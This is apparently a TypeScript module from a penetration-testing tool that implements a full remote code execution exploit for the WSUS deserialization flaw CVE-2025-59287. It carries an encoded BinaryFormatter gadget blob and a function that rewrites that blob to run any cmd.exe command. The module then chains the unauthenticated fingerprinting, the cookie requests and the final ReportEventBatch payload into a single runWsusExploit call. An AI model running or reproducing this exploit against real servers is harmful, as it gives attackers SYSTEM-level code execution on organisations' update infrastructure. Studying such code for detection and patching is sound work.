/**
 * Windows Server Update Services (WSUS) — CVE-2025-59287 helpers.
 *
 * WSUS's ReportingWebService ReportEventBatch deserializes the
 * SynchronizationUpdateErrorsKey MiscData value with SoapFormatter; the
 * embedded TextFormattingRunProperties XAML gadget spawns a process
 * (ObjectDataProvider → Process.StartInfo → cmd). Public PoC: hawktrace.
 *
 * Detection: unauthenticated GetRollupConfiguration SOAP call answers with a
 * ServerId. Everything is read-only except the final ReportEventBatch POST.
 */

import http from "node:http";
import https from "node:https";
import { randomUUID } from "node:crypto";

const TIMEOUT_MS = 15_000;

/** Original PoC blob (BinaryFormatter TextFormattingRunProperties whose XAML runs `cmd /c calc`). */
const TEMPLATE_B64 =
  "AAEAAAD/////AQAAAAAAAAAMAgAAAF5NaWNyb3NvZnQuUG93ZXJTaGVsbC5FZGl0b3IsIFZlcnNpb249My4wLjAuMCwgQ3VsdHVyZT1OZXV0cmFsLCBQdWJsaWNLZXlUb2tlbj0zMWJmMzg1NmFkMzY0ZTM1BQEAAABCTWljcm9zb2Z0LlZpc3VhbFN0dWRpby5UZXh0LkZvcm1hdHRpbmcuVGV4dEZvcm1hdHRpbmdSdW5Qcm9wZXJ0aWVzAQAAAA9Gb3JlZ3JvdW5kQnJ1c2gBAgAAAAYDAAAAswU8P3htbCB2ZXJzaW9uPSIxLjAiIGVuY29kaW5nPSJ1dGYtMTYiPz4NCjxPYmplY3REYXRhUHJvdmlkZXIgTWV0aG9kTmFtZT0iU3RhcnQiIElzSW5pdGlhbExvYWRFbmFibGVkPSJGYWxzZSIgeG1sbnM9Imh0dHA6Ly9zY2hlbWFzLm1pY3Jvc29mdC5jb20vd2luZngvMjAwNi94YW1sL3ByZXNlbnRhdGlvbiIgeG1sbnM6c2Q9ImNsci1uYW1lc3BhY2U6U3lzdGVtLkRpYWdub3N0aWNzO2Fzc2VtYmx5PVN5c3RlbSIgeG1sbnM6eD0iaHR0cDovL3NjaGVtYXMubWljcm9zb2Z0LmNvbS93aW5meC8yMDA2L3hhbWwiPg0KICA8T2JqZWN0RGF0YVByb3ZpZGVyLk9iamVjdEluc3RhbmNlPg0KICAgIDxzZDpQcm9jZXNzPg0KICAgICAgPHNkOlByb2Nlc3MuU3RhcnRJbmZvPg0KICAgICAgICA8c2Q6UHJvY2Vzc1N0YXJ0SW5mbyBBcmd1bWVudHM9Ii9jIGNhbGMiIFN0YW5kYXJkRXJyb3JFbmNvZGluZz0ie3g6TnVsbH0iIFN0YW5kYXJkT3V0cHV0RW5jb2Rpbmc9Int4Ok51bGx9IiBVc2VyTmFtZT0iIiBQYXNzd29yZD0ie3g6TnVsbH0iIERvbWFpbj0iIiBMb2FkVXNlclByb2ZpbGU9IkZhbHNlIiBGaWxlTmFtZT0iY21kIiAvPg0KICAgICAgPC9zZDpQcm9jZXNzLlN0YXJ0SW5mbz4NCiAgICA8L3NkOlByb2Nlc3M+DQogIDwvT2JqZWN0RGF0YVByb3ZpZGVyLk9iamVjdEluc3RhbmNlPg0KPC9PYmplY3REYXRhUHJvdmlkZXI+Cw==";

function xmlAttr(s: string): string {
  return s.replace(/&/g, "&amp;").replace(/"/g, "&quot;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}

function xmlText(s: string): string {
  return s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}

function sevenBitEncode(n: number): Buffer {
  const out: number[] = [];
  let v = n;
  do {
    let b = v & 0x7f;
    v >>= 7;
    if (v > 0) b |= 0x80;
    out.push(b);
  } while (v > 0);
  return Buffer.from(out);
}

/** Rebuild the BinaryFormatter gadget blob with an arbitrary cmd.exe command. */
export function buildSoapFormatterGadgetBase64(command: string): string {
  const buf = Buffer.from(TEMPLATE_B64, "base64");
  const i = buf.indexOf(Buffer.from("<?xml"));
  if (i < 2) throw new Error("WSUS gadget template is malformed.");
  // 7-bit encoded little-endian length sits right before the XML string: walk
  // back over continuation bytes (high bit set) to find the first length byte.
  let start = i - 1;
  while (start > 0 && (buf[start - 1]! & 0x80) !== 0) start--;
  let len = 0;
  let shift = 0;
  for (let k = start; k < i; k++) {
    len |= (buf[k]! & 0x7f) << shift;
    shift += 7;
  }
  const xml = buf.subarray(i, i + len).toString("latin1");
  const marker = 'Arguments="/c calc"';
  if (!xml.includes(marker)) throw new Error("WSUS gadget template Arguments not found.");
  const replaced = xml.replace(marker, `Arguments="${xmlAttr(`/c ${command}`)}"`);
  const prefix = buf.subarray(0, start);
  const suffix = buf.subarray(i + len);
  const rebuilt = Buffer.concat([prefix, sevenBitEncode(replaced.length), Buffer.from(replaced, "latin1"), suffix]);
  return rebuilt.toString("base64");
}

/** The inner SoapFormatter SOAP envelope carrying the gadget (the `SynchronizationUpdateErrorsKey` value). */
export function buildWsusGadgetXml(command: string): string {
  const b64 = buildSoapFormatterGadgetBase64(command);
  return (
    '<SOAP-ENV:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" ' +
    'xmlns:SOAP-ENC="http://schemas.xmlsoap.org/soap/encoding/" xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/" ' +
    'xmlns:clr="http://schemas.microsoft.com/soap/encoding/clr/1.0" SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">' +
    '<SOAP-ENV:Body><a1:DataSet id="ref-1" xmlns:a1="http://schemas.microsoft.com/clr/nsassem/System.Data/System.Data%2C%20Version%3D4.0.0.0%2C%20Culture%3Dneutral%2C%20PublicKeyToken%3Db77a5c561934e089">' +
    '<DataSet.RemotingFormat xsi:type="a1:SerializationFormat" xmlns:a1="http://schemas.microsoft.com/clr/nsassem/System.Data/System.Data%2C%20Version%3D4.0.0.0%2C%20Culture%3Dneutral%2C%20PublicKeyToken%3Db77a5c561934e089">Binary</DataSet.RemotingFormat>' +
    '<DataSet.DataSetName id="ref-3"></DataSet.DataSetName><DataSet.Namespace href="#ref-3"/><DataSet.Prefix href="#ref-3"/>' +
    "<DataSet.CaseSensitive>false</DataSet.CaseSensitive><DataSet.LocaleLCID>1033</DataSet.LocaleLCID><DataSet.EnforceConstraints>false</DataSet.EnforceConstraints>" +
    '<DataSet.ExtendedProperties xsi:type="xsd:anyType" xsi:null="1"/><DataSet.Tables.Count>1</DataSet.Tables.Count><DataSet.Tables_0 href="#ref-4"/></a1:DataSet>' +
    `<SOAP-ENC:Array id="ref-4" xsi:type="SOAP-ENC:base64">${b64}</SOAP-ENC:Array></SOAP-ENV:Body></SOAP-ENV:Envelope>`
  );
}

function postXml(
  url: string,
  headers: Record<string, string>,
  body: string
): Promise<{ status: number; body: string }> {
  return new Promise((resolve, reject) => {
    let u: URL;
    try {
      u = new URL(url);
    } catch {
      reject(new Error("Bad WSUS URL."));
      return;
    }
    const isHttps = u.protocol === "https:";
    const mod = isHttps ? https : http;
    const req = mod.request(
      {
        hostname: u.hostname,
        port: u.port ? Number(u.port) : isHttps ? 443 : 80,
        path: `${u.pathname}${u.search}`,
        method: "POST",
        headers: { ...headers, "Content-Length": Buffer.byteLength(body) },
        ...(isHttps ? { rejectUnauthorized: false } : {}),
        timeout: TIMEOUT_MS,
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on("data", (c: Buffer) => chunks.push(c));
        res.on("end", () => resolve({ status: res.statusCode ?? 0, body: Buffer.concat(chunks).toString("utf8") }));
      }
    );
    req.on("timeout", () => req.destroy(new Error("WSUS request timed out.")));
    req.on("error", reject);
    req.end(body);
  });
}

function decodeXmlEntities(s: string): string {
  return s
    .replace(/&lt;/g, "<")
    .replace(/&gt;/g, ">")
    .replace(/&quot;/g, '"')
    .replace(/&apos;/g, "'")
    .replace(/&amp;/g, "&");
}

function tagText(xml: string, tag: string): string | null {
  const m = xml.match(new RegExp(`<${tag}(?:\\s[^>]*)?>([\\s\\S]*?)</${tag}>`));
  return m ? decodeXmlEntities(m[1]!.trim()) : null;
}

/** Unauthenticated WSUS fingerprint: GetRollupConfiguration answers with a ServerId. */
export async function wsusRollup(baseUrl: string): Promise<{ ok: boolean; serverId: string | null; status: number; body: string }> {
  const soap =
    '<?xml version="1.0" encoding="utf-8"?>' +
    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>' +
    '<GetRollupConfiguration xmlns="http://www.microsoft.com/SoftwareDistribution">' +
    '<cookie xmlns:i="http://www.w3.org/2001/XMLSchema-instance" i:nil="true"/>' +
    "</GetRollupConfiguration></soap:Body></soap:Envelope>";
  const res = await postXml(
    `${baseUrl.replace(/\/$/, "")}/ReportingWebService/ReportingWebService.asmx`,
    {
      "Content-Type": "text/xml; charset=utf-8",
      SOAPAction: '"http://www.microsoft.com/SoftwareDistribution/GetRollupConfiguration"',
      "User-Agent": "Windows-Update-Agent",
    },
    soap
  );
  const serverId = tagText(res.body, "ServerId");
  const ok = res.status === 200 && (Boolean(serverId) || /GetRollupConfigurationResponse/i.test(res.body));
  return { ok, serverId, status: res.status, body: res.body.slice(0, 2000) };
}

async function wsusAuthCookie(baseUrl: string, serverId: string): Promise<string | null> {
  const soap =
    '<?xml version="1.0" encoding="utf-8"?>' +
    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>' +
    '<GetAuthorizationCookie xmlns="http://www.microsoft.com/SoftwareDistribution/Server/SimpleAuthWebService">' +
    `<clientId>${xmlText(serverId)}</clientId><targetGroupName></targetGroupName><dnsName>parasiite.local</dnsName>` +
    "</GetAuthorizationCookie></soap:Body></soap:Envelope>";
  const res = await postXml(
    `${baseUrl.replace(/\/$/, "")}/SimpleAuthWebService/SimpleAuth.asmx`,
    {
      "Content-Type": "text/xml; charset=utf-8",
      SOAPAction: '"http://www.microsoft.com/SoftwareDistribution/Server/SimpleAuthWebService/GetAuthorizationCookie"',
    },
    soap
  );
  return res.status === 200 ? tagText(res.body, "CookieData") : null;
}

async function wsusClientCookie(
  baseUrl: string,
  authCookie: string
): Promise<{ expiration: string; encryptedData: string } | null> {
  const now = new Date().toISOString().replace(/\.\d{3}Z$/, "Z");
  const soap =
    '<?xml version="1.0" encoding="utf-8"?>' +
    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>' +
    '<GetCookie xmlns="http://www.microsoft.com/SoftwareDistribution/Server/ClientWebService">' +
    `<authCookies><AuthorizationCookie><PlugInId>SimpleTargeting</PlugInId><CookieData>${xmlText(authCookie)}</CookieData></AuthorizationCookie></authCookies>` +
    '<oldCookie xmlns:i="http://www.w3.org/2001/XMLSchema-instance" i:nil="true"/>' +
    `<lastChange>${now}</lastChange><currentTime>${now}</currentTime><protocolVersion>1.20</protocolVersion>` +
    "</GetCookie></soap:Body></soap:Envelope>";
  const res = await postXml(
    `${baseUrl.replace(/\/$/, "")}/ClientWebService/Client.asmx`,
    {
      "Content-Type": "text/xml; charset=utf-8",
      SOAPAction: '"http://www.microsoft.com/SoftwareDistribution/Server/ClientWebService/GetCookie"',
    },
    soap
  );
  if (res.status !== 200) return null;
  const expiration = tagText(res.body, "Expiration");
  const encryptedData = tagText(res.body, "EncryptedData");
  if (!expiration || !encryptedData) return null;
  return { expiration, encryptedData };
}

/** Final trigger: ReportEventBatch with the SoapFormatter gadget in SynchronizationUpdateErrorsKey. */
export async function wsusSendEvent(
  baseUrl: string,
  cookie: { expiration: string; encryptedData: string },
  gadgetXml: string
): Promise<{ ok: boolean; status: number; body: string }> {
  const now = new Date().toISOString();
  const targetSid = randomUUID();
  const eventId = randomUUID();
  const soap =
    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenc="http://schemas.xmlsoap.org/soap/encoding/">' +
    '<soap:Body><ReportEventBatch xmlns="http://www.microsoft.com/SoftwareDistribution">' +
    `<cookie><Expiration>${xmlText(cookie.expiration)}</Expiration><EncryptedData>${xmlText(cookie.encryptedData)}</EncryptedData></cookie>` +
    `<clientTime>${now}</clientTime>` +
    '<eventBatch xmlns:q1="http://www.microsoft.com/SoftwareDistribution" soapenc:arrayType="q1:ReportingEvent[1]"><ReportingEvent>' +
    "<BasicData><TargetID>" +
    `<Sid>${targetSid}</Sid></TargetID><SequenceNumber>0</SequenceNumber><TimeAtTarget>${now}</TimeAtTarget><EventInstanceID>${eventId}</EventInstanceID>` +
    "<NamespaceID>2</NamespaceID><EventID>389</EventID><SourceID>301</SourceID>" +
    "<UpdateID><UpdateID>00000000-0000-0000-0000-000000000000</UpdateID><RevisionNumber>0</RevisionNumber></UpdateID>" +
    "<Win32HResult>0</Win32HResult><AppName>LocalServer</AppName></BasicData><ExtendedData>" +
    `<MiscData soapenc:arrayType="xsd:string[2]"><string>Administrator=SYSTEM</string><string>SynchronizationUpdateErrorsKey=${xmlText(gadgetXml)}</string></MiscData>` +
    "</ExtendedData><PrivateData><ComputerDnsName></ComputerDnsName><UserAccountName></UserAccountName></PrivateData>" +
    "</ReportingEvent></eventBatch></ReportEventBatch></soap:Body></soap:Envelope>";
  const res = await postXml(
    `${baseUrl.replace(/\/$/, "")}/ReportingWebService/ReportingWebService.asmx`,
    {
      "Content-Type": "text/xml; charset=utf-8",
      Accept: "text/xml",
      SOAPAction: '"http://www.microsoft.com/SoftwareDistribution/ReportEventBatch"',
      "User-Agent": "Windows-Update-Agent",
    },
    soap
  );
  return { ok: res.status === 200 && /true/i.test(res.body), status: res.status, body: res.body.slice(0, 2000) };
}

/** End-to-end WSUS check used by the exploit connector. */
export async function runWsusExploit(
  baseUrl: string,
  command: string
): Promise<{ ok: boolean; steps: string[]; serverId: string | null }> {
  const steps: string[] = [];
  const rollup = await wsusRollup(baseUrl);
  if (!rollup.ok) {
    steps.push(`GetRollupConfiguration → HTTP ${rollup.status} (not WSUS or unreachable)`);
    return { ok: false, steps, serverId: null };
  }
  const serverId = rollup.serverId ?? randomUUID();
  steps.push(`GetRollupConfiguration → HTTP 200 (ServerId ${serverId.slice(0, 36)})`);
  const authCookie = await wsusAuthCookie(baseUrl, serverId);
  if (!authCookie) {
    steps.push("GetAuthorizationCookie returned no CookieData");
    return { ok: false, steps, serverId };
  }
  steps.push(`GetAuthorizationCookie → CookieData (${authCookie.length} chars)`);
  const cookie = await wsusClientCookie(baseUrl, authCookie);
  if (!cookie) {
    steps.push("ClientWebService GetCookie returned no EncryptedData (patched or different protocol version)");
    return { ok: false, steps, serverId };
  }
  steps.push("ClientWebService GetCookie → reporting cookie obtained");
  const sent = await wsusSendEvent(baseUrl, cookie, buildWsusGadgetXml(command));
  steps.push(`ReportEventBatch → HTTP ${sent.status}${sent.ok ? " (accepted)" : " (not accepted)"}`);
  return { ok: sent.ok, steps, serverId };
}
